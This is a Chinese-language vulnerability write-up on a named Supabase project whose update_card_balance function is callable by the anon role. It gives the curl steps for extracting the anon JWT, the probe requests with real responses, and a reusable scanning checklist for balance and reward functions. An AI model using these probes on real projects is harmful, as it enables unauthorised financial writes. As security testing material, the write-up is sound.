# Supabase `public.update_card_balance` 未对 anon REVOKE EXECUTE：NUL/22P05 零写入判据 + GET 只读事务 25006 直透证明 UPDATE 在执行路径且无 EXCEPTION 兜底

## 0. 一句话结论（三层，必须分开写）

Supabase 项目（ref `gmnlzlvbrzdymemmmjpy`）的 SECURITY DEFINER 写函数

```
public.update_card_balance(card_id, delta)      -- delta 为 numeric
```

零账号、零 Cookie，只带前端 bundle 里硬编码的 anon JWT（`apikey` + `Authorization: Bearer` 双头）：

| # | 结论 | 判据 |
|---|---|---|
| A · 权限面 | anon **未**被 REVOKE EXECUTE ⇒ 调用可进入函数体 | NUL 探针 → `400 / 22P05`；同探针在已 REVOKE 函数上 → `401 / 42501` |
| B · 写原语面 | 函数体内**确有一条 UPDATE 且位于执行路径上**；该 25006 **原样透传**（未被 EXCEPTION 捕获）⇒ 无「先写后抛→回滚」兜底，**命中行时写会 COMMIT** | GET 形态（PostgREST 只读事务）→ `HTTP 405` + body `{"code":"25006","message":"cannot execute UPDATE in a read-only transaction"}` |
| C · 行级效果面 | **未证**可篡改余额 | 4 个 card_id 配 `delta=0` 零净 + `Prefer: return=representation` 全回 `200 / []`，md5 与基线逐字节相同 |

> **不超卖**：25006 只证「UPDATE 语句被执行路径覆盖」，**不证能命中行** —— PostgreSQL 在只读事务下对任何数据修改语句**在执行前即拒绝**，与是否匹配到行无关。因此本条定级 high（零凭据卡余额/卡状态写原语可达），不得宣称「已可篡改卡余额」。

## 1. 与既有条目的关系

本条是 kb#27760（同一函数、同一漏洞面）的**合并刷新**，新增增量来自 finding 2903 / task#197：

| 来源 | 已证内容 |
|---|---|
| finding 2175 / 任务#211（kb#27760 原版） | anon 函数级 EXECUTE 漏配；NUL/22P05 型无关零写入探针；ACL 先于取值转换的对照 |
| kb#27757 / 任务#197（同项目另一函数） | GET 只读事务 25006 判据的应用，且该函数把 25006 包进 200 自定义信封 |
| **finding 2903 / 任务#197（本条新增）** | ① `update_card_balance` 的 GET 形态 **25006 原样透传为 405**；② 与 `process_bidirectional_reward` 的 200 信封形成**对照** ⇒ 该函数体内**没有 EXCEPTION 回滚兜底**；③ `delta` 精确类型为 **numeric**（22P02 实证）；④ 排除「PostgREST 兜底放行」的双 oracle（22P02 + PGRST202 假名） |

**这条差分的复用价值**：同一项目里两个写函数，同样吐 25006，一个外层是 200 自定义信封（有 EXCEPTION 兜底、写会被回滚），一个是 405 裸 PG 错误（无兜底、命中行即提交）。**「体内错误是否被包装」就是判断有无回滚兜底的现成指纹**，不需要源码。

## 2. 前置条件

- 目标前端可达；从首页/登录页引用的 JS chunk **现取** anon JWT（随构建轮换，勿抄死值）：

```bash
curl -sk --noproxy '*' "https://<FRONTEND>/" -o idx.html
grep -oE '/assets/[^\"]+\.js|/static/[^\"]+\.js|/_next/static/chunks/[^\"]+\.js' idx.html | sort -u
curl -sk --noproxy '*' "https://<FRONTEND><chunk>" -o app.js
grep -oE 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9[A-Za-z0-9._-]+' app.js | sort -u
# 解 payload：{"iss":"supabase","ref":"<REF>","role":"anon","exp":<远期>}
```

- **必须直连**：`curl --noproxy '*'`（python 用 `urllib` + `ProxyHandler({})`）。经 mitm 代理会 TLS `unexpected eof`，是本类目标最常见的假阴性来源。
- `apikey` 与 `Authorization: Bearer` **两个头同时**带 anon JWT；POST 带 `Content-Type: application/json`，GET 不带 body。
- 串行 ≥2s，单函数 ≤3 发。
- 本实例：`<REF> = gmnlzlvbrzdymemmmjpy`，入口 `https://gmnlzlvbrzdymemmmjpy.supabase.co/rest/v1/rpc/update_card_balance`。

```bash
SB=https://<REF>.supabase.co; ANON='<现取的 anon JWT>'
AH=(-H "apikey: $ANON" -H "Authorization: Bearer $ANON" -H 'Content-Type: application/json')
```

## 3. 复现步骤

### 步骤 0：基线——anon JWT 有效

```http
GET /auth/v1/settings HTTP/1.1
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <ANON>
```

实测：`200`（约 609B，含 `external`/`disable_signup`/`mailer_autoconfirm`）。若此步 401，后面的结论全部无效。

### 步骤 1：签名负控——错形参名必须 404 PGRST202

```http
POST /rest/v1/rpc/update_card_balance
{"zz_a":0}
```

实测：

```json
HTTP 404
{"code":"PGRST202","details":"Searched for the function public.update_card_balance with parameter zz_a ...",
 "message":"Could not find the function public.update_card_balance(zz_a) in the schema cache"}
```

判读：PostgREST 先按「函数名 + 形参名集合」解析签名；`details` 只回显传入的假名 ⇒ 排除「对任何 JSON 都兜底放行」。**404 不是权限结论**。

### 步骤 2：类型 oracle——`delta` 是 numeric

```http
POST /rest/v1/rpc/update_card_balance
{"card_id":0,"delta":"zzz_not_numeric"}
```

实测：

```json
HTTP 400
{"code":"22P02","message":"invalid input syntax for type numeric: \"zzz_not_numeric\""}
```

判读：请求真的被解析成对具体函数的调用、进入 PG 参数绑定，形参 `delta` 确定为 **numeric** —— 第二个排除兜底放行的 oracle。

### 步骤 3：核心判据一——EXECUTE 归属 anon（NUL/22P05，零执行零写入）

```http
POST /rest/v1/rpc/update_card_balance HTTP/1.1
apikey: <ANON>
Authorization: Bearer <ANON>
Content-Type: application/json

{"card_id":"\u0000","delta":"\u0000"}
```

实测：`HTTP 400` `{"code":"22P05","details":"\\u0000 cannot be converted to text.","message":"unsupported Unicode escape sequence"}`

判读：**没有 42501** ⇒ anon 已过 EXECUTE；`22P05` 来自取值转换 ⇒ 已进参数绑定；绑定失败 ⇒ 函数体零执行、零写入。`\u0000` 对全部 PG 类型都不可转换，故本探针型无关、不需要知道类型、不需要真实主键。

### 步骤 4：不可省的阴性对照（ACL 顺序）

用**完全相同的 NUL 探针**打同项目已知被 REVOKE 的函数：

```http
POST /rest/v1/rpc/claim_festival_campaign  {"p_campaign_id":"\u0000","p_user_id":"\u0000"}  → 401 {"code":"42501","message":"permission denied for function claim_festival_campaign"}
POST /rest/v1/rpc/claim_gpt365_pro20       {"p_order_id":"\u0000","p_override":"\u0000"}   → 401 42501
POST /rest/v1/rpc/claim_pro5x_recharge     {"p_order_id":"\u0000","p_override":"\u0000"}   → 401 42501
POST /rest/v1/rpc/create_grok_order        {4× "\u0000"}                                    → 401 42501
```

判读：同样的 `\u0000` 在这里**没有**变成 22P05，而是先被 ACL 拦下 ⇒ 检查顺序是 **EXECUTE → 参数取值转换**。没有这一步，22P05 的因果解释不成立。

### 步骤 5：核心判据二（本轮增量）——GET 只读事务 25006 直透

```http
GET /rest/v1/rpc/update_card_balance?card_id=0&delta=0 HTTP/1.1
Host: <REF>.supabase.co
apikey: <ANON>
Authorization: Bearer <ANON>
```

实测：

```json
HTTP 405
{"code":"25006","details":null,"hint":null,
 "message":"cannot execute UPDATE in a read-only transaction"}
```

判读三点：

1. PostgREST 对 **GET/HEAD** 使用**只读事务**，`25006` 只能由函数体内的写类语句触发 ⇒ **函数体内确有一条 UPDATE，且位于执行路径上**（不是死代码、不在提前 RETURN 之后）。
2. 该错误**原样透传为 405**，说明函数体内**没有** `EXCEPTION` 捕获 ⇒ 没有「先写后抛 → 回滚到 SAVEPOINT」兜底 ⇒ **一旦命中 card_id，写会 COMMIT**。
3. **必须看到 body 里的 PG `code:25006`**。裸 405（网关/方法不允许、无 PG body）时本判据不可用 —— 这与 kb#27757 §5 判读表中「GET → 405 / 网关拒绝」是两种不同情形，别混。

### 步骤 6：阳性对照 + 反衬（同一项目另一写函数有 EXCEPTION 兜底）

```http
POST /rest/v1/rpc/process_bidirectional_reward
{"p_order_id":0,"p_referee_id":0,"p_referrer_id":0,"p_reward_amount":0}
```

实测：`HTTP 200 / 139B / Content-Range: 0-0/*`

```json
{"success":false,"message":"Failed to process bidirectional reward",
 "error":"Referrer user not found: 0","error_detail":"P0001"}
```

判读：① 当轮通道与判据有效（阳性对照）；② 同类函数把体内错误（含 25006）包成 200 自定义信封 ⇒ **有** EXCEPTION 兜底。与步骤 5 的 405 直透形成对照，正是「有无回滚兜底」的判据。

### 步骤 7：行级效果——零净探测（本轮到此为止）

```http
POST /rest/v1/rpc/update_card_balance
Prefer: return=representation
Content-Type: application/json

{"card_id":1,"delta":0}
```

实测：`HTTP 200 / 2B / [] / md5 d751713988987e9331980363e24189ce`，与 `card_id=0` 基线**逐字节相同**；`card_id=0/1/-1` 共 3 发全空集；历史 1~11/999999999/null 同为空集 ⇒ 预设证伪条件（同一 card_id 换 delta=0 得到逐字节相同回吐）达成，故不宣称可改余额。

## 4. 判读表

| 观察 | 结论 |
|---|---|
| `200` + `[]` | 有 EXECUTE、函数体执行，但零净（无行命中或 delta=0），需换可观测副作用才能升级 |
| `400 / 22P05`（PG 层，details 含 `cannot be converted to text`） | 该角色**已过 EXECUTE**，函数体未执行（零写入） |
| `400 / 22P02`（`invalid input syntax for type numeric`） | 已进入参数绑定，反证真实签名与形参类型 |
| `401 / 42501` | 该函数已 REVOKE（正常阴性，同时是 ACL 顺序对照） |
| `404 / PGRST202` | 形参名不匹配或函数不存在，**不能**当权限结论（最值钱的假阴性来源） |
| **GET `405` + body `25006`** | **函数体内写语句真实存在且在执行路径上，且未被 EXCEPTION 捕获（无回滚兜底）** |
| GET `405` 无 PG body / 网关拒绝 | 该实例不允许 GET 调 RPC，回退 POST + 零净回读 |
| GET `200` + 正常业务体 | 该参数路径未触达写语句（提前 return/条件分支），**不等于**函数只读 |
| **`200` + 自定义 JSON 信封（如 `success:false` + `error_detail`）** | 体内错误被 EXCEPTION 捕获 ⇒ 有回滚兜底（对照样本） |

**常见误判**：把任何 400 都当 22P05 —— 必须看 body 的 `code`/`details` 是否来自 PostgreSQL。把裸 405 当 25006 结论 —— 必须看 body。看到 `success:false` 就当「没打进去」—— 先看 `error_detail`：`P0001` 已进函数体，`25006` 已进到写语句。

## 5. 边界（不超卖，也别越红线）

- 仅证到：**anon 函数级 EXECUTE + 写 UPDATE 在执行路径 + 无 EXCEPTION 回滚兜底**。
- **未**证能命中行、**未**观测行级余额变化、**未**读回卡实体。
- 本目标的表侧行数/md5 前后比对判据**无效**：`GET /rest/v1/cdk_cards` 与 `/rest/v1/card_transactions` 对 anon 恒 `200` + `Content-Range: */0`（RLS 全遮蔽），既不能判写入是否发生也不能读回卡。
- 未猜任何真实 card_id 做增量、未遍历 id、未改他人卡、未猜凭据、未做 DoS。
- 行级验证的正确姿势：先用自建可控卡（若前台支持开卡）再 ±0/±1 回滚，而不是猜 id —— 需另行授权的最小写入。

## 6. 常见失败原因

1. `curl: (35) TLS unexpected eof` / `000`：走了代理 → 加 `--noproxy '*'` 或 `ProxyHandler({})`。
2. `401` 且无 42501：anon JWT 取错/过期 → 先跑步骤 0。
3. `401 42501`：函数已 REVOKE —— 正常阴性，不是请求写错。
4. `404 PGRST202`：形参名不对（多/少/拼错）或该函数确不存在；用「假名 404 → 真名 22P05」的差值确认签名。
5. `400` 但 code 不是 22P05/22P02：可能是前置层在解析 JSON，换 NUL 写法或改用 `delta=0` 零净实调判据（见 kb#27680 §4）。
6. GET 被 405 挡住且 body 无 PG code：该实例/网关不允许 GET 调 RPC，25006 判据不可用 → 回退 POST + 零净回读。
7. 只带 `apikey` 不带 `Authorization`：部分实例回 401，按本文双头写法。
8. 高频连发被限流：串行 ≥2s，单函数 ≤3 发。

## 7. 复用要点

1. Supabase 项目先从前端 bundle 取 anon JWT，再对候选 RPC 做**四态判定**：`200`（有 EXECUTE）/ `401 42501`（已 REVOKE）/ `404 PGRST202`（签名不符或不存在）/ `400 22Pxx`（有 EXECUTE 且已进 PG 绑定）。
2. 判「有没有 EXECUTE」优先用 **NUL 22P05 探针**：型无关、零写入、不需知道类型、不需真实主键；**必须**配一条「同 NUL 探针 → 401 42501」的对照。
3. 判「函数体里有没有写、写在哪」用 **GET 只读事务 25006**：GET 是只读事务，写语句必炸；看 body 的 PG code，不看裸状态码。同 URL 改 POST 即读写事务，可用于业务异常观察。
4. 判「写会不会被回滚」用**包装指纹**：体内错误被包成 `200 + 自定义信封` ⇒ 有 EXCEPTION 兜底（净零）；原样透传 `4xx/5xx + PG code` ⇒ 无兜底（命中行即提交）。同项目内找同族函数做对照样本最省事。
5. 同项目选点优先扫 `*balance*` / `*reward*` 资金语义写函数族：它们普遍放开 EXECUTE，而 `claim_*` / `create_*_order` 一族普遍 `401/42501`。
6. 拿到「有 EXECUTE + 写完就提交」后就可以停手写报告；不要为了凑行级证据去猜 id 发增量 —— 那是篡改，不是验证。